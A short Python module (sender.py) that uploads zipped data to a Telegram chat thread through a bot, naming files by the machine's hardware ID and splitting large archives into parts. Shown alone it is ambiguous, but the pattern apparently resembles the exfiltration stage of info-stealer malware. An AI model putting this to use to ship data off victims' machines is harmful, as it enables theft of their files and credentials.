# sender.py
import asyncio
from config import LOG_TOPIC_ID, ZIP_LIMIT
from utils import hwid

async def send_zip(bot, chat_id: int, data: bytes, label: str):
    name = f"{hwid()}_{label}.zip"
    if len(data) <= ZIP_LIMIT:
        await bot.send_document(
            chat_id, data, filename=name,
            message_thread_id=LOG_TOPIC_ID
        )
        return
    # сплит — режем на части
    part = 1
    for i in range(0, len(data), ZIP_LIMIT):
        chunk = data[i:i + ZIP_LIMIT]
        await bot.send_document(
            chat_id, chunk, filename=f"{name}.part{part}",
            message_thread_id=LOG_TOPIC_ID
        )
        part += 1
